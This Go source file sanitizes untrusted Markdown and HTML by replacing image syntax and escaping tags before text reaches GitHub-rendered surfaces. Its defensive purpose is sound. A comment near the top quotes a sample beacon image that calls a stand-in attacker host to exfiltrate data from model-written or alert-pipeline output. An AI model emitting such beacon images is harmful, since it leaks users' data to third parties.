// SPDX-License-Identifier: Apache-2.0

package okf

import (
	"regexp"
	"strings"

	"github.com/Smana/runlore/internal/catalog"
)

// imageRe matches Markdown image syntax: ![alt text](url). Alt text and URL
// may be anything the model or alert pipeline wrote — an attacker-influenced
// investigation body could carry ![](https://attacker/beacon?data=...) which
// GitHub auto-fetches on render, leaking the KB URL and timing to a third party.
var imageRe = regexp.MustCompile(`!\[([^\]]*)\]\([^)]*\)`)

// NeutralizeImages replaces every Markdown image in untrusted body text with a
// non-fetching inline code span so the intent (there was an image reference) is
// preserved for reviewers while GitHub never issues an outbound fetch. Applied
// to all body text that reaches GitHub-rendered surfaces (issue body, PR body,
// KB entry file body).
func NeutralizeImages(s string) string {
	return imageRe.ReplaceAllStringFunc(s, func(m string) string {
		// Extract the alt text (between ![ and ]) for the replacement label.
		alt := imageRe.FindStringSubmatch(m)
		if len(alt) < 2 || alt[1] == "" {
			return "`[image]`"
		}
		return "`[image: " + alt[1] + "]`"
	})
}

// DefuseMarkup is NeutralizeImages plus what its regex cannot see: an image
// whose alt text holds a bracket or an escaped bracket (`![a[b]](u)`, `![a\]](u)`)
// keeps its "![" escaped to "!&#91;", and raw HTML (`<img src=...>`) keeps its
// "<" escaped to "&lt;". The text stays readable; no renderer fetches from it.
// It is the same defusal internal/thread applies to chat notes. A second pass
// changes nothing.
//
// In code a renderer shows an entity as it is written, so `<none>` or `List<String>` is
// left alone there, provided that it is no HTML element. That is safe even where the
// text only looks like code: a bare tag that no HTML defines loads and hides nothing.
func DefuseMarkup(s string) string { return defuse(s, func(string) bool { return false }) }

// entryMarkerRE matches a line that is a marker RunLore writes in an entry: that of an
// appended note (NoteMarker) or of a verified fix (kbresolve).
var entryMarkerRE = regexp.MustCompile(`^<!-- runlore-(?:note:[0-9a-f]{16}|resolution:[0-9a-f]{8}) -->$`)

// DefuseEntry is DefuseMarkup for the body of an entry, which keeps RunLore's own markers.
func DefuseEntry(body string) string { return defuse(body, entryMarkerRE.MatchString) }

func defuse(s string, keep func(line string) bool) string {
	s = strings.ReplaceAll(NeutralizeImages(s), "![", "!&#91;")
	if !strings.Contains(s, "<") {
		return s
	}
	lines := strings.Split(s, "\n")
	fenced := catalog.FencedLines(lines)
	for i, line := range lines {
		if keep(line) {
			continue
		}
		// Between the backticks of a line, every other part is a code span.
		parts := strings.Split(line, "`")
		for j := range parts {
			code := fenced[i] || (j%2 == 1 && j < len(parts)-1)
			parts[j] = escapeTags(parts[j], code)
		}
		lines[i] = strings.Join(parts, "`")
	}
	return strings.Join(lines, "\n")
}

// escapeTags escapes each "<" that begins a tag, an end tag, a comment or a declaration:
// every form a renderer treats as markup. In code it leaves placeholders.
func escapeTags(s string, code bool) string {
	var b strings.Builder
	for {
		i := strings.IndexByte(s, '<')
		if i < 0 || i == len(s)-1 {
			b.WriteString(s)
			return b.String()
		}
		b.WriteString(s[:i])
		s = s[i+1:]
		if c := s[0] | 0x20; (c >= 'a' && c <= 'z' || s[0] == '!' || s[0] == '/' || s[0] == '?') && (!code || !placeholder(s)) {
			b.WriteString("&lt;")
		} else {
			b.WriteByte('<')
		}
	}
}

// placeholder reports whether what follows a "<" is a name that no HTML element has, closed
// at once: <pod-name>.
func placeholder(s string) bool {
	n := 0
	for n < len(s) && (s[n] == '-' || s[n] == '_' || s[n] == '.' || s[n] >= '0' && s[n] <= '9' || s[n]|0x20 >= 'a' && s[n]|0x20 <= 'z') {
		n++
	}
	return n > 0 && n < len(s) && s[n] == '>' && !htmlElements[strings.ToLower(s[:n])]
}

// htmlElements names every element of HTML, the obsolete ones included, and the two that
// open another vocabulary.
var htmlElements = func() map[string]bool {
	m := map[string]bool{}
	for _, name := range strings.Fields(`
		a abbr acronym address applet area article aside audio b base basefont bdi bdo bgsound big blink
		blockquote body br button canvas caption center cite code col colgroup command content data
		datalist dd del details dfn dialog dir div dl dt element em embed fencedframe fieldset figcaption
		figure font footer form frame frameset h1 h2 h3 h4 h5 h6 head header hgroup hr html i iframe image
		img input ins isindex kbd keygen label layer legend li link listing main map mark marquee math menu
		menuitem meta meter multicol nav nextid nobr noembed noframes nolayer noscript object ol optgroup
		option output p param picture plaintext portal pre progress q rb rbc rp rt rtc ruby s samp script
		search section select selectedcontent shadow slot small source spacer span strike strong style sub
		summary sup svg table tbody td template textarea tfoot th thead time title tr track tt u ul var
		video wbr xml xmp`) {
		m[name] = true
	}
	return m
}()
